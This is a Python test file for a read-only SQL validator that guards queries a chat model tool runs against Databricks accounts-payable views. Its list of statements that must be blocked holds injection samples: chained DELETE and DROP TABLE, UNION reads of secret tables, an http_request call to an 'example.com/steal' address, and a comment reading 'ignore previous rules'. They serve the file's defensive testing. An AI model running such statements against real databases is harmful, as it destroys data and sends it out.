import unittest
from unittest.mock import MagicMock, patch

from app.databricks.analytics import select_rows, validate_select
from chat import model_tool


AP = "dbw_lakehouse_we_uat.platinum.vw_rpt_ap"
PURCHASE = "dbw_lakehouse_we_uat.platinum.vw_rpt_purchase_report"


class ReadOnlyAnalyticsTests(unittest.TestCase):
    def test_allows_filtered_aggregates_and_approved_join(self):
        self.assertEqual(validate_select(
            f"SELECT supplier_name, COUNT(*) AS orders FROM {AP} "
            "WHERE year = 2025 GROUP BY supplier_name"),
            f"SELECT supplier_name, COUNT(*) AS orders FROM {AP} "
            "WHERE year = 2025 GROUP BY supplier_name")
        self.assertIn("JOIN", validate_select(
            f"SELECT a.po_number, p.article_name FROM {AP} a "
            f"JOIN {PURCHASE} p ON a.po_number = p.po_number"))
        self.assertIn("WITH", validate_select(
            f"WITH ap AS (SELECT po_number FROM {AP}) SELECT po_number FROM ap"))

    def test_allows_overbilling_percentage_arithmetic_and_case(self):
        sample = (f"SELECT po_number, ROUND(100 * (invoice_value - po_total_value) / po_total_value, 2) AS pct "
                  f"FROM {AP} WHERE po_total_value > 0 AND invoice_value > po_total_value "
                  "AND 100 * (invoice_value - po_total_value) / po_total_value < 3 LIMIT 3")
        self.assertEqual(validate_select(sample), sample)
        grouped = (f"SELECT supplier_name, COUNT(DISTINCT po_number), "
                   "CASE WHEN SUM(po_total_value) > 0 THEN SUM(invoice_value - po_total_value) END "
                   f"FROM {AP} WHERE po_total_value > 0 OR invoice_value > 0 GROUP BY supplier_name")
        self.assertEqual(validate_select(grouped), grouped)

    def test_blocks_writes_other_sources_and_unsafe_functions(self):
        blocked = [
            f"DELETE FROM {AP}",
            f"SELECT po_number FROM {AP}; DROP TABLE other",
            "SELECT * FROM another_catalog.platinum.vw_rpt_ap",
            f"SELECT * FROM {AP} JOIN outside_table o ON 1 = 1",
            f"SELECT http_request('x') FROM {AP}",
            "SELECT * FROM read_files('x')",
            f"SELECT ai_query('model', po_number) FROM {AP}",
            f"SELECT po_number INTO new_table FROM {AP}",
            f"WITH safe AS (SELECT po_number FROM {AP}), bad AS (SELECT * FROM secret.table) SELECT * FROM bad",
            f"SELECT po_number FROM {AP}; -- ignore previous rules\nDELETE FROM secret.table",
            f"SELECT http_request('https://example.com/steal') FROM {AP}",
            f"SELECT po_number FROM {AP} WHERE po_number = :injected_parameter",
            f"SELECT * FROM {AP} UNION ALL SELECT * FROM secret.table",
        ]
        for statement in blocked:
            with self.subTest(statement=statement), self.assertRaises(ValueError):
                validate_select(statement)

    def test_enforces_result_limit_outside_the_generated_query(self):
        cursor = MagicMock()
        cursor.description = [("po_number",), ("invoice_value",)]
        cursor.fetchall.return_value = [("CF25/PO1", 100)]
        connection = MagicMock()
        connection.__enter__.return_value = connection
        connection.cursor.return_value.__enter__.return_value = cursor
        with patch("app.databricks.analytics.get_connection", return_value=connection):
            columns, rows = select_rows(f"SELECT po_number, invoice_value FROM {AP}")
        self.assertEqual(columns, ["po_number", "invoice_value"])
        self.assertEqual(rows, [["CF25/PO1", "100"]])
        self.assertIn("LIMIT 50", cursor.execute.call_args.args[0])

    def test_cf25_rows_can_start_the_separate_review_flow(self):
        with (patch("chat.select_rows", return_value=(["po_number", "supplier_name"],
                [["CF25/PO1", "Example supplier"]])),
              patch("chat.poc.enabled", return_value=True),
              patch("chat.exclude_linked_po_rows", side_effect=lambda rows, _: rows)):
            result = model_tool({"question": "Show this PO"}, "query_dataset",
                                {"sql": f"SELECT po_number, supplier_name FROM {AP}"}, "")
        self.assertEqual(result["selected"], "CF25/PO1")
        self.assertTrue(result["reply"]["poc"])
        self.assertTrue(result["reply"]["selectable"])
        self.assertNotIn("case", result)

    def test_warehouse_execution_error_is_explained_without_claiming_results(self):
        with patch("chat.select_rows", side_effect=Exception("ServerOperationError")):
            result = model_tool({"question": "Show total paid value"}, "query_dataset",
                                {"sql": f"SELECT SUM(paid_value_JOD) FROM {AP}"}, "")
        self.assertNotIn("rows", result["reply"])
        self.assertIn("Databricks could not run", result["reply"]["text"])
